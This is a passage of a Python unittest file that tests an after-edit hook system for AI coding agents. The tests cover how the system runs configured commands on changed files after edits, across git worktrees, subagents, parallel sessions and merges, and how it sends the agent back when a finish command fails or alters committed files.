        self.file.write_text("changed")
        self.finish()

        self.assertEqual(self.log(), ["src/a.cs", "src/a.cs"])

    def test_failing_finish_command_sends_the_agent_back_once(self):
        (self.project / ".agents/after-edit.json").write_text(json.dumps({
            "finish": ["{python} -c \"print('jb failed'); raise SystemExit(1)\" {changed}"],
        }))

        first = json.loads(self.finish())

        self.assertEqual(first["decision"], "block")
        self.assertIn("jb failed", first["reason"])
        self.assertEqual(self.finish(), "")

    def test_finish_without_changes_runs_nothing(self):
        (self.project / ".agents/after-edit.json").write_text(json.dumps({"finish": [self.LOG + "x"]}))
        (self.project / ".git/info/exclude").write_text("log.txt\n")
        git(self.project, "add", "-A")
        git(self.project, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "base")

        self.finish()

        self.assertEqual(self.log(), [])

    def commit(self, root=None):
        git(root or self.project, "add", "-A")
        git(root or self.project, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "c")

    def worktree(self):
        (self.project / ".git/info/exclude").write_text("log.txt\ntool.txt\n.worktrees/\n")
        self.commit()
        git(self.project, "worktree", "add", "-q", "-b", "task", ".worktrees/t1")
        return self.project / ".worktrees/t1"

    def test_edit_in_a_worktree_runs_there_on_the_path_inside_it(self):
        self.configure(self.LOG + "{changed:*.cs}")
        tree = self.worktree()

        self.edit(tree / "src/a.cs")

        self.assertEqual((tree / "log.txt").read_text().split(), ["src/a.cs"])
        self.assertFalse((self.project / "log.txt").exists())

    def test_cwd_wins_over_the_project_dir(self):
        self.configure(self.LOG + "{changed:*.cs}")
        tree = self.worktree()
        call = {"tool_name": "Edit", "tool_input": {"file_path": "src/a.cs"}, "cwd": str(tree)}

        subprocess.run([sys.executable, str(AFTER_EDIT)], input=json.dumps(call), text=True, check=True,
                       env={**os.environ, "CLAUDE_PROJECT_DIR": str(self.project)})

        self.assertEqual((tree / "log.txt").read_text().split(), ["src/a.cs"])

    def test_finish_covers_files_edited_and_committed_during_the_turn(self):
        (self.project / ".agents/after-edit.json").write_text(json.dumps({"finish": [self.LOG + "{changed:*.cs}"]}))
        (self.project / ".git/info/exclude").write_text("log.txt\n")
        self.commit()
        self.file.write_text("edited")
        self.edit()
        self.commit()

        self.finish()
        self.finish()

        self.assertEqual(self.log(), ["src/a.cs"])

    def test_subagent_edits_in_a_worktree_run_when_the_subagent_stops(self):
        (self.project / ".agents/after-edit.json").write_text(json.dumps({"finish": [self.LOG + "{changed:*.cs}"]}))
        tree = self.worktree()
        (tree / "src/a.cs").write_text("edited")
        self.edit(tree / "src/a.cs", agent_id="sub1")
        self.commit(tree)

        self.finish()
        self.assertFalse((tree / "log.txt").exists())
        self.finish(agent_id="sub1")

        self.assertEqual((tree / "log.txt").read_text().split(), ["src/a.cs"])

    def test_finish_leaves_the_worktree_of_a_parallel_session_alone(self):
        (self.project / ".agents/after-edit.json").write_text(json.dumps({"finish": [self.LOG + "{changed:*.cs}"]}))
        tree = self.worktree()
        (tree / "src/a.cs").write_text("edited")
        self.edit(tree / "src/a.cs", session_id="one")

        self.finish(session_id="two")
        self.assertFalse((tree / "log.txt").exists())
        self.finish(session_id="one")

        self.assertEqual((tree / "log.txt").read_text().split(), ["src/a.cs"])

    def test_log_of_a_session_that_never_finished_is_dropped_after_a_week(self):
        (self.project / ".agents/after-edit.json").write_text(json.dumps({"finish": [self.LOG + "{changed:*.cs}"]}))
        for session, days in (("old", 8), ("running", 6)):
            self.edit(session_id=session)
            changed = time.time() - days * 24 * 60 * 60
            os.utime(self.project / f".git/harness-after-edit/{session}-main.txt", (changed, changed))

        self.finish(session_id="new")

        logs = [path.name for path in (self.project / ".git/harness-after-edit").glob("*.txt")]
        self.assertEqual(logs, ["running-main.txt"])

    def test_finish_that_changes_a_committed_file_sends_the_agent_back_to_commit(self):
        (self.project / ".agents/after-edit.json").write_text(json.dumps({
            "finish": ["{python} -c \"import sys; open(sys.argv[1], 'a').write('!')\" {changed:*.cs}"],
        }))
        self.shell("git status")
        self.commit()
        self.edit()

        result = json.loads(self.finish())

        self.assertEqual(result["decision"], "block")
        self.assertIn("Commit the result", result["reason"])
        self.assertIn("src/a.cs", result["reason"])

    def test_finish_covers_files_the_shell_wrote_and_committed(self):
        self.on_finish(self.LOG + "{changed:*.cs}")

        self.shell("echo edited > src/a.cs && git commit -qam edited")
        self.finish()
        self.finish()

        self.assertEqual(self.log(), ["src/a.cs"])

    def test_finish_covers_commits_no_hook_saw(self):
        self.on_finish(self.LOG + "{changed:*.cs}")
        self.shell("git status")
        self.file.write_text("edited")
        self.commit()

        self.finish()

        self.assertEqual(self.log(), ["src/a.cs"])

    def test_subagent_that_commits_in_a_worktree_runs_there_when_it_stops(self):
        self.on_finish(self.LOG + "{changed:*.cs}")
        commands = (
            "cd .worktrees/{0} && echo {0} > src/a.cs && git commit -qam edited",
            "echo {0} > .worktrees/{0}/src/a.cs && git -C .worktrees/{0} commit -qam edited",
        )
        for name, command in zip(("one", "two"), commands):
            with self.subTest(command):
                git(self.project, "worktree", "add", "-q", "-b", name, f".worktrees/{name}")

                self.shell(command.format(name), agent_id=name)
                self.finish(agent_id=name)

                self.assertEqual(self.log(self.project / ".worktrees" / name), ["src/a.cs"])

    def test_subagent_that_only_reads_a_worktree_runs_nothing_there(self):
        self.on_finish(self.LOG + "{changed:*.cs}")
        tree = self.project / ".worktrees/t1"
        (tree / "src/a.cs").write_text("edited")

        self.shell("git -C .worktrees/t1 diff && git -C .worktrees/t1 log --grep commit", agent_id="reader")
        self.finish(agent_id="reader")

        self.assertEqual(self.log(tree), [])

    def test_merge_runs_on_the_files_no_finish_has_seen(self):
        self.on_finish(self.LOG + "{changed:*.cs}")
        for name in ("seen", "missed"):
            git(self.project, "worktree", "add", "-q", "-b", name, f".worktrees/{name}")
            self.shell(f"cd .worktrees/{name} && echo x > src/{name}.cs && git add . && git commit -qm c", agent_id=name)

        self.finish(agent_id="seen")
        self.shell("git merge -q --no-edit seen missed")
        self.finish()

        self.assertEqual(self.log(), ["src/missed.cs"])

    def test_merge_covers_a_subagent_that_never_finished(self):
        self.on_finish(self.LOG + "{changed:*.cs}")
        tree = self.project / ".worktrees/t1"
        (tree / "src/a.cs").write_text("edited")
        self.edit(tree / "src/a.cs", agent_id="killed")
        for stamp in self.project.glob(".git/**/harness-after-edit.json"):
            stamp.write_text(json.dumps({**json.loads(stamp.read_text()), "since": int(time.time()) - 100}))

        with mock.patch.dict(os.environ, {"GIT_COMMITTER_DATE": f"@{int(time.time()) - 50} +0000"}):
            self.commit(tree)

        self.shell("git merge -q task && git worktree remove .worktrees/t1")
        self.finish()

        self.assertEqual(self.log(), ["src/a.cs"])

    def test_finish_leaves_out_what_others_committed(self):
        self.on_finish(self.LOG + "{changed:*.cs}")
        self.finish()
        others = tempfile.TemporaryDirectory()
        self.addCleanup(others.cleanup)
        git(others.name, "clone", "-q", str(self.project), ".")
        git(others.name, "checkout", "-q", "-b", "theirs")
        git(self.project, "remote", "add", "origin", others.name)

        def they_commit(name):
            (Path(others.name) / f"src/{name}.cs").write_text("theirs")
            git(others.name, "add", "-A")
            git(others.name, "-c", "user.name=o", "-c", "user.email=o@o", "commit", "-qm", name)

        they_commit("pulled")
        self.shell("git pull -q --ff-only origin theirs")
        self.shell("git checkout -qb feature HEAD~1 && git commit -q --allow-empty -m c && git merge -q --no-edit -")
        self.assertTrue((self.project / "src/pulled.cs").is_file())
        self.finish()
        self.assertEqual(self.log(), [])

        they_commit("a")
        self.shell("echo mine > src/a.cs && git commit -qam mine && git fetch -q origin")
        self.shell("git merge origin/theirs || git status")
        self.assertTrue((self.project / ".git/MERGE_HEAD").is_file(), "a conflict")
        self.shell("echo both > src/a.cs && git add -A && git commit -qm both")
        they_commit("later")
        self.shell("git fetch -q origin && git merge -q --no-edit origin/theirs")
        they_commit("picked")
        self.shell("git fetch -q origin && git cherry-pick origin/theirs")
        self.finish()
        self.assertEqual(self.log(), ["src/a.cs"], "only the file both changed")

    def test_finish_waits_for_the_branch_a_commit_was_left_on(self):
        self.on_finish(self.LOG + "{changed:*.cs}")
        self.shell("git checkout -qb feature && echo edited > src/a.cs && git commit -qam edited && git checkout -q -")

        self.finish()
        self.assertEqual(self.log(), [], "the other branch has the old file")
        self.shell("git checkout -q feature")
        self.finish()

        self.assertEqual(self.log(), ["src/a.cs"])

    def test_finish_notices_a_change_in_the_second_of_a_commit(self):
        self.on_finish(self.LOG + "{changed:*.cs}")

        self.edit_in_the_second_of_a_commit(self.file, "y")
        self.finish()

        self.assertEqual(self.log(), ["src/a.cs"])

    def test_finish_takes_only_files_changed_since_the_last_one(self):
        self.on_finish(self.LOG + "{changed:*.cs}")
        self.file.write_text("1")
        (self.project / "src/b.cs").write_text("1")

        self.finish()
        (self.project / "src/b.cs").write_text("2")
        self.finish()

        self.assertEqual(self.log(), ["src/a.cs src/b.cs", "src/b.cs"])

    def test_undone_fixes_are_made_again(self):
        self.on_finish(self.FORMAT)
        self.shell("echo edited > src/a.cs && git commit -qam edited")

        sent_back = [bool(self.finish())]
        for active in (True, True, False):
            git(self.project, "checkout", "-q", ".")
            sent_back.append(bool(self.finish(stop_hook_active=active)))
            self.assertEqual(self.file.read_text().strip(), "EDITED")

        self.assertEqual(sent_back, [True, True, False, True], "twice a turn")

    def test_fixes_undone_in_a_later_turn_are_made_again(self):
        self.on_finish(self.FORMAT)
        self.shell("echo edited > src/a.cs && git commit -qam edited")
        self.finish()
        self.shell("git commit -qam fixes")
        self.assertEqual(self.finish(stop_hook_active=True), "")

        self.shell("git reset -q --hard HEAD~1")

        self.assertIn("src/a.cs", self.finish())
        self.assertEqual(self.file.read_text().strip(), "EDITED")

    def test_committed_fixes_do_not_run_again(self):
        self.on_finish(self.FORMAT, self.LOG + "{changed:*.cs}")
        self.shell("echo edited > src/a.cs && git commit -qam edited")

        self.assertIn("src/a.cs", self.finish())
        self.shell("git commit -qam fixes")

        self.assertEqual(self.finish(stop_hook_active=True), "")
        self.assertEqual(self.log(), ["src/a.cs"])

    def test_subagent_that_undoes_fixes_in_a_worktree_is_sent_back_again(self):
        self.on_finish(self.FORMAT)
        self.shell("cd .worktrees/t1 && echo edited > src/a.cs && git commit -qam edited", agent_id="sub1")
        self.assertIn("src/a.cs", self.finish(agent_id="sub1"))

        self.shell("git -C .worktrees/t1 checkout -q .", agent_id="sub1")

        self.assertIn("src/a.cs", self.finish(agent_id="sub1", stop_hook_active=True))

    def test_failed_finish_command_runs_again_once_the_agent_was_sent_back(self):
        self.on_finish(self.RESTORED, self.LOG + "{changed:*.cs}")
        self.file.write_text("edited")

        self.assertIn("tool missing", self.finish())
        (self.project / "tool.txt").touch()

        self.assertEqual(self.finish(stop_hook_active=True), "")
        self.assertEqual(self.log(), ["src/a.cs"] * 2)

    def test_files_of_a_failed_finish_wait_for_the_next_change(self):
        self.on_finish(self.RESTORED, self.LOG + "{changed:*.cs}")
        self.shell("echo edited > src/a.cs && git commit -qam edited")
        self.finish()
        self.assertEqual(self.finish(stop_hook_active=True), "", "told once")
        (self.project / "log.txt").unlink()

        self.finish()
        self.assertEqual(self.log(), [], "a new turn that changed nothing")
        (self.project / "src/b.cs").write_text("y")
        self.finish()

        self.assertEqual(self.log(), ["src/a.cs src/b.cs"])

    def test_edits_in_another_repository_run_its_own_commands(self):
        self.on_finish(self.LOG + "own {changed:*.cs}")
        for config, expected in ({"finish": [self.LOG + "theirs {changed:*.cs}"]}, ["theirs src/b.cs"]), (None, []):
            with self.subTest(config):
                other = tempfile.TemporaryDirectory()
                self.addCleanup(other.cleanup)
                root = Path(other.name).resolve()
                git(root, "init")
                (root / "src").mkdir()
                (root / "src/b.cs").write_text("y")
                if config:
                    (root / ".agents").mkdir()
                    (root / ".agents/after-edit.json").write_text(json.dumps(config))

                here = {"CLAUDE_PROJECT_DIR": str(self.project)}
                for folder in (root, self.project):
                    (root / "src/b.cs").write_text(folder.name)
                    (root / "log.txt").unlink(missing_ok=True)
                    self.edit(root / "src/b.cs", env=here, cwd=str(folder))
                    self.finish(env=here)

                    self.assertEqual(self.log(root), expected)

    def test_broken_config_of_a_worktree_is_reported_once(self):
        self.on_finish(self.LOG + "{changed:*.cs}")
        (self.project / ".worktrees/t1/.agents/after-edit.json").write_text("{")
        self.shell("git -C .worktrees/t1 commit -qam broken", agent_id="sub1")

        self.assertIn("invalid JSON", self.finish(agent_id="sub1"))
        self.assertEqual(self.finish(agent_id="sub1"), "")

    def test_state_of_an_earlier_version_counts_as_none(self):
        self.on_finish(self.LOG + "{changed:*.cs}")
        (self.project / ".git/harness-after-edit.json").write_text("7fdc0c141803e765ea66745a4b72e0d51269e078")
        self.file.write_text("edited")

        self.finish()
        self.finish()

        self.assertEqual(self.log(), ["src/a.cs"])

    def test_every_target_records_commits_from_the_shell(self):
        run("sync", str(self.project), "after-edit")

        claude = json.loads((self.project / ".claude/settings.json").read_text())["hooks"]
        codex = json.loads((self.project / ".codex/hooks.json").read_text())["hooks"]
        devin = json.loads((self.project / ".devin/hooks.v1.json").read_text())

        for hooks, tool in ((claude, "Bash"), (codex, "Bash"), (devin, "exec")):
            matchers = [entry["matcher"] for entry in hooks["PreToolUse"] if "record" in entry["hooks"][0]["command"]]
            self.assertEqual(len(matchers), 1)
            self.assertRegex(tool, matchers[0])

    def test_subagents_finish_where_the_agent_tells_when_they_stop(self):
        run("sync", str(self.project), "after-edit", "--targets", "claude,codex")

        for path in (".claude/settings.json", ".codex/hooks.json"):
            hooks = json.loads((self.project / path).read_text())["hooks"]
            self.assertIn("finish", hooks["SubagentStop"][0]["hooks"][0]["command"])

    def test_devin_patch_runs_the_command_on_every_file_it_names(self):
        (self.project / "src/b.cs").write_text("y")
        self.configure("{python} -c \"import sys; open(sys.argv[1], 'a').write('!')\" {changed:*.cs}")
        patch = "*** Begin Patch\n*** Update File: src/a.cs\n@@\n*** Add File: src/b.cs\n+y\n*** End Patch\n"

        self.edit(tool="apply_patch", tool_input={"input": patch}, env={"DEVIN_PROJECT_DIR": str(self.project)})

        self.assertEqual(self.file.read_text(), "x!")
        self.assertEqual((self.project / "src/b.cs").read_text(), "y!")

    def test_other_agents_get_the_hook_after_patches_and_at_the_end(self):
        run("sync", str(self.project), "after-edit", "--targets", "codex,devin")

        devin = json.loads((self.project / ".devin/hooks.v1.json").read_text())
        codex = json.loads((self.project / ".codex/hooks.json").read_text())["hooks"]

        for agent, hooks in (("devin", devin), ("codex", codex)):
            self.assertRegex("apply_patch", hooks["PostToolUse"][0]["matcher"])
            self.assertIn("finish", hooks["Stop"][0]["hooks"][0]["command"])
            self.assertEqual(hooks["Stop"][0]["hooks"][0]["timeout"], 900)
            self.assertTrue((self.project / f".{agent}/hooks/after-edit.py").is_file())


if __name__ == "__main__":
    unittest.main()
